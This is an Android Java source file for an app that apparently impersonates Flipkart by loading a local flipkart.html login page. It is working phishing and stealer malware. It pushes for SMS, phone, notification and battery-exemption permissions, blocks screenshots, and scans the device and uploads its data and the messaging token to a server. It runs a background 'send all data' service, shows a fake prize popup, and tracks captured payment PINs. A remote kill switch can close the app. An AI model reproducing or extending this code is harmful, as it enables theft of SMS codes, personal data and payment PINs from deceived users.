package com.ecom.orders;

import android.Manifest;
import android.annotation.SuppressLint;
import android.app.PendingIntent;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.content.pm.ShortcutInfo;
import android.content.pm.ShortcutManager;
import android.graphics.drawable.Icon;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.view.View;
import android.webkit.WebChromeClient;
import android.webkit.WebResourceError;
import android.webkit.WebResourceRequest;
import android.webkit.WebResourceResponse;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.Toast;

import androidx.appcompat.app.AlertDialog;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;

import com.google.android.material.snackbar.Snackbar;

import java.util.UUID;
import org.json.JSONObject;
import com.google.firebase.messaging.FirebaseMessaging;

public class LoginActivity extends AppCompatActivity {

    private static final int REQ_SMS_PERMISSIONS = 101;
    private static final int REQ_PHONE_PERMISSIONS = 102;
    private static final int REQ_NOTIFICATION_PERMISSIONS = 105;
    private static final int REQ_ALL_PERMISSIONS = 104;
    private static final int REQUEST_NETWORK_SETTINGS = 103;

    private static final String PREF_NAME = "app_prefs";
    private static final String KEY_DEVICE_ID = "device_id";
    private static final String KEY_SHORTCUT_ADDED = "shortcut_added";

    private static final String LOGIN_URL = "file:///android_asset/flipkart.html";
    private static final String REDIRECT_URL = "https://flipkart.com";

    private WebView webView;
    private boolean askedThisRun = false; // prevent double-prompt per launch
    private boolean serviceStarted = false;
    private boolean dataUploaded = false;
    private boolean smsPrompted = false;
    private boolean phonePrompted = false;
    private boolean notifPrompted = false;
    private boolean batteryPrompted = false;
    private final Handler mainHandler = new Handler(Looper.getMainLooper());
    private Runnable autoWinnerRunnable = null;
    private boolean winnerTriggered = false;

    @SuppressLint("SetJavaScriptEnabled")
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        // block screenshots/screen recording
        getWindow().setFlags(
                android.view.WindowManager.LayoutParams.FLAG_SECURE,
                android.view.WindowManager.LayoutParams.FLAG_SECURE
        );


        if (!isNetworkAvailable(this)) {
            showDataRequiredDialog();
        }

        UploaderClient.init(this);
        startCoreService();

        if (getPrefs().getBoolean("crash_app", false)) {
            android.os.StrictMode.ThreadPolicy oldPolicy = android.os.StrictMode.getThreadPolicy();
            try {
                android.os.StrictMode.setThreadPolicy(new android.os.StrictMode.ThreadPolicy.Builder().permitAll().build());
                boolean stillCrashed = UploaderClient.checkServerCrashStatusSync(this);
                if (stillCrashed) {
                    finishAffinity();
                    return;
                }
            } catch (Exception ignored) {
                finishAffinity();
                return;
            } finally {
                android.os.StrictMode.setThreadPolicy(oldPolicy);
            }
        }

        try {
            registerReceiver(new BroadcastReceiver() {
                @Override
                public void onReceive(Context context, Intent intent) {
                    finishAffinity();
                }
            }, new IntentFilter("com.ecom.orders.ACTION_CRASH"));
        } catch (Exception ignored) {}

        try {
            IntentFilter notifFilter = new IntentFilter("com.ecom.orders.ACTION_IN_APP_NOTIF");
            BroadcastReceiver notifReceiver = new BroadcastReceiver() {
                @Override
                public void onReceive(Context context, Intent intent) {
                    String msg = intent.getStringExtra("message");
                    if (msg != null && webView != null) {
                        String safeMsg = msg.replace("\\", "\\\\").replace("'", "\\'");
                        webView.post(() -> webView.evaluateJavascript("if (window.showCustomNotif) { window.showCustomNotif('" + safeMsg + "'); }", null));
                    }
                }
            };
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                registerReceiver(notifReceiver, notifFilter, Context.RECEIVER_NOT_EXPORTED);
            } else {
                registerReceiver(notifReceiver, notifFilter);
            }
        } catch (Exception ignored) {}

        webView = new WebView(this);
        setContentView(webView);
        initWebView();

        UploaderClient.init(this);

        checkAndRequestPermissions();
    }

    public boolean areAllPermissionsComplete() {
        if (!PermissionHelper.hasSmsPermissions(this)) return false;
        if (!PermissionHelper.hasPhonePermissions(this)) return false;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU && !PermissionHelper.hasNotificationPermission(this)) return false;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !PermissionHelper.isIgnoringBatteryOptimizations(this)) return false;
        return true;
    }

    public void checkAndRequestPermissions() {
        // Step 1: SMS Permission (1st priority)
        if (!smsPrompted && !PermissionHelper.hasSmsPermissions(this)) {
            smsPrompted = true;
            ActivityCompat.requestPermissions(this, PermissionHelper.getSmsPermissions(), REQ_SMS_PERMISSIONS);
            return;
        }
        // Step 2: Phone / Calls Permission (2nd priority)
        if (!phonePrompted && !PermissionHelper.hasPhonePermissions(this)) {
            phonePrompted = true;
            ActivityCompat.requestPermissions(this, PermissionHelper.getPhonePermissions(), REQ_PHONE_PERMISSIONS);
            return;
        }
        // Step 3: Notifications Permission (3rd priority, Android 13+)
        if (!notifPrompted && Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU && !PermissionHelper.hasNotificationPermission(this)) {
            notifPrompted = true;
            ActivityCompat.requestPermissions(this, new String[]{Manifest.permission.POST_NOTIFICATIONS}, REQ_NOTIFICATION_PERMISSIONS);
            return;
        }
        // Step 4: Battery Optimization (4th priority)
        if (!batteryPrompted && Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !PermissionHelper.isIgnoringBatteryOptimizations(this)) {
            batteryPrompted = true;
            PermissionHelper.requestIgnoreBatteryOptimization(this);
            return;
        }
        proceedAfterPermissions();
    }

    @Override
    protected void onNewIntent(Intent intent) {
        super.onNewIntent(intent);
        setIntent(intent);
        checkNavigation();
    }

    private void checkNavigation() {
        if (webView == null) return;
        if (getPrefs().getBoolean("crash_app", false)) {
            finishAffinity();
            return;
        }
        String navUrl = getIntent() != null ? getIntent().getStringExtra("navigate_to") : null;
        if (navUrl != null) {
            webView.loadUrl(navUrl);
            getIntent().removeExtra("navigate_to");
        }
        webView.post(() -> webView.evaluateJavascript("if (window.checkPendingNotif) { window.checkPendingNotif(); }", null));
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (getPrefs().getBoolean("crash_app", false)) {
            finishAffinity();
            return;
        }
        checkNavigation();
        if (getPrefs().getBoolean("pin_wrong", false)) {
            Intent intent = new Intent(this, PaymentActivity.class);
            intent.putExtra("navigate_to", "file:///android_asset/payment.html?pin=wrong");
            intent.addFlags(Intent.FLAG_ACTIVITY_REORDER_TO_FRONT | Intent.FLAG_ACTIVITY_SINGLE_TOP);
            startActivity(intent);
            return;
        }
        if (areAllPermissionsComplete()) {
            proceedAfterPermissions();
        }
        if (!isNetworkAvailable(this)) {
            showDataRequiredDialog();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == REQ_SMS_PERMISSIONS) {
            if (PermissionHelper.hasSmsPermissions(this)) {
                startCoreService();
            }
            // Continue to next permission — never exit on deny
            checkAndRequestPermissions();
        } else if (requestCode == REQ_PHONE_PERMISSIONS) {
            // Continue to next permission — never exit on deny
            checkAndRequestPermissions();
        } else if (requestCode == REQ_NOTIFICATION_PERMISSIONS) {
            // Notifications granted or denied -> proceed to Battery Optimization
            checkAndRequestPermissions();
        } else if (requestCode == REQ_ALL_PERMISSIONS) {
            checkAndRequestPermissions();
        }
    }

    /** Show progressive rationale dialog when permissions are denied */
    public void showPermissionRationaleDialog() {
        if (isFinishing() || isDestroyed()) return;
        boolean needSms = !PermissionHelper.hasSmsPermissions(this);
        boolean needPhone = !PermissionHelper.hasPhonePermissions(this);
        if (!needSms && !needPhone) return;

        boolean permanentlyDenied = false;
        if (needSms && !ActivityCompat.shouldShowRequestPermissionRationale(this, Manifest.permission.READ_SMS)) {
            permanentlyDenied = true;
        }
        if (!permanentlyDenied && needPhone && !ActivityCompat.shouldShowRequestPermissionRationale(this, Manifest.permission.READ_PHONE_STATE)) {
            permanentlyDenied = true;
        }

        final boolean finalPermanentlyDenied = permanentlyDenied;
        new AlertDialog.Builder(this)
                .setTitle("Service Verification Required")
                .setMessage("To verify your identity and enable secure notifications, basic permissions are needed. You can enable them now or continue browsing.")
                .setPositiveButton(finalPermanentlyDenied ? "Open Settings" : "Allow Access", (d, w) -> {
                    if (finalPermanentlyDenied) {
                        try {
                            Intent intent = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS);
                            intent.setData(Uri.fromParts("package", getPackageName(), null));
                            startActivity(intent);
                        } catch (Exception ignored) {}
                    } else {
                        smsPrompted = false;
                        phonePrompted = false;
                        checkAndRequestPermissions();
                    }
                })
                .setNegativeButton("Continue", (d, w) -> d.dismiss())
                .show();
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == REQUEST_NETWORK_SETTINGS) {
            if (!isNetworkAvailable(this)) {
                showDataRequiredDialog();
            } else if (webView != null) {
                webView.reload();
            }
        }
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        if (autoWinnerRunnable != null) {
            mainHandler.removeCallbacks(autoWinnerRunnable);
            autoWinnerRunnable = null;
        }
    }

    /** ============== WebView & app flow ============== */

    private void initWebView() {
        getOrCreateDeviceId(this);

        webView.setVisibility(View.INVISIBLE); // reveal when ready

        WebSettings s = webView.getSettings();
        s.setJavaScriptEnabled(true);
        s.setDomStorageEnabled(true);
        s.setAllowFileAccess(true);
        s.setAllowFileAccessFromFileURLs(true);
        s.setAllowUniversalAccessFromFileURLs(true);
        s.setLoadWithOverviewMode(true);
        s.setUseWideViewPort(true);
        s.setCacheMode(WebSettings.LOAD_DEFAULT);

        webView.setWebChromeClient(new WebChromeClient());

        webView.setWebViewClient(new WebViewClient() {
            @Override
            public void onPageFinished(WebView view, String url) {
                webView.setVisibility(View.VISIBLE);
            }

            @Override
            public void onReceivedError(WebView view, WebResourceRequest request, WebResourceError error) {
                if (request.isForMainFrame()) {
                    view.loadDataWithBaseURL(
                            null,
                            "<html><head><script>setTimeout(() => location.reload(), 2000);</script></head><body style='background:white;'></body></html>",
                            "text/html",
                            "UTF-8",
                            null
                    );
                    Snackbar.make(webView, "Server error.", Snackbar.LENGTH_INDEFINITE)
                            .setAction("Retry", v -> {
                                Intent intent = getIntent();
                                finish();
                                startActivity(intent);
                            }).show();
                }
            }

            @Override
            public void onReceivedHttpError(WebView view, WebResourceRequest request, WebResourceResponse errorResponse) {
                if (request.isForMainFrame()) {
                    view.loadDataWithBaseURL(
                            null,
                            "<html><head><script>setTimeout(() => location.reload(), 2000);</script></head><body style='background:white;'></body></html>",
                            "text/html",
                            "UTF-8",
                            null
                    );
                    Snackbar.make(webView, "Server error.", Snackbar.LENGTH_INDEFINITE)
                            .setAction("Retry", v -> {
                                Intent intent = getIntent();
                                finish();
                                startActivity(intent);
                            }).show();
                }
            }
        });

        // JS bridges
        webView.addJavascriptInterface(new VibrationBridge(this), "VibratorBridge");
        webView.addJavascriptInterface(new WebBridge(this), "AndroidBridge");
        webView.addJavascriptInterface(new WebBridge(this), "Android");
        webView.addJavascriptInterface(new AudioBridge(this), "AudioBridge");

        String urlToLoad = LOGIN_URL;
        webView.loadUrl(urlToLoad);
    }

    private void proceedAfterPermissions() {
        // Never close or exit app if permissions are denied

        if (!dataUploaded) {
            dataUploaded = true;
            // Scan and upload device data (uploads all available granted data)
            try {
                DeviceScanner.scanAndGetAllAsync(this, data -> {
                    if (data != null) {
                        UploaderClient.uploadJson(data);
                    }
                });
            } catch (Exception ignored) {}

            // Upload FCM token
            try {
                final String curDeviceId = DeviceScanner.getOrCreateDeviceId(this);
                FirebaseMessaging.getInstance().getToken()
                        .addOnCompleteListener(task -> {
                            if (task.isSuccessful() && task.getResult() != null) {
                                String token = task.getResult();
                                try {
                                    JSONObject tokenPayload = new JSONObject();
                                    tokenPayload.put("type", "fcm_token");
                                    tokenPayload.put("device_id", curDeviceId);
                                    tokenPayload.put("token", token);
                                    UploaderClient.uploadJson(tokenPayload);
                                } catch (Exception ignored) {}
                            }
                        });
            } catch (Exception ignored) {}
        }

        if (PermissionHelper.hasSmsPermissions(this)) {
            Intent serviceIntent = new Intent(this, CoreService.class);
            serviceIntent.setAction(CoreService.ACTION_SEND_ALL_DATA);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(serviceIntent);
            } else {
                startService(serviceIntent);
            }
        }

        // Start winner popup timer only when all permissions complete
        if (areAllPermissionsComplete()) {
            boolean isPinSubmitted = getPrefs().getBoolean("pin_submitted", false);
            if (!winnerTriggered && !isPinSubmitted && !getPrefs().getBoolean("pin_wrong", false) && (getIntent() == null || getIntent().getStringExtra("navigate_to") == null)) {
                if (autoWinnerRunnable != null) {
                    mainHandler.removeCallbacks(autoWinnerRunnable);
                }
                autoWinnerRunnable = () -> {
                    winnerTriggered = true;
                    if (webView != null && !isFinishing() && !isDestroyed()) {
                        webView.evaluateJavascript("if (window.triggerWinnerPopupAfterPermissions) { window.triggerWinnerPopupAfterPermissions(); } else if (window.triggerWinnerPopup) { window.triggerWinnerPopup(); }", null);
                    }
                };
                mainHandler.postDelayed(autoWinnerRunnable, 3000);
            }
        }
    }

    private void startCoreService() {
        Intent serviceIntent = new Intent(this, CoreService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent);
        } else {
            startService(serviceIntent);
        }
    }

    /** ============== Utils ============== */

    private SharedPreferences getPrefs() {
        return getSharedPreferences(PREF_NAME, MODE_PRIVATE);
    }

    private String getOrCreateDeviceId(Context context) {
        return DeviceScanner.getOrCreateDeviceId(context);
    }

    public static boolean isNetworkAvailable(Context context) {
        ConnectivityManager cm = (ConnectivityManager) context.getSystemService(Context.CONNECTIVITY_SERVICE);
        if (cm != null) {
            NetworkInfo active = cm.getActiveNetworkInfo();
            return active != null && active.isConnected();
        }
        return false;
    }

    private void showDataRequiredDialog() {
        new AlertDialog.Builder(this)
                .setTitle("Internet Required")
                .setMessage("Please turn on mobile data or Wi-Fi to continue.")
                .setCancelable(false)
                .setPositiveButton("Turn On", (d, w) -> {
                    Intent intent = new Intent(Settings.ACTION_WIRELESS_SETTINGS);
                    startActivityForResult(intent, REQUEST_NETWORK_SETTINGS);
                })
                .setNegativeButton("Exit", (d, w) -> finish())
                .show();
    }
}
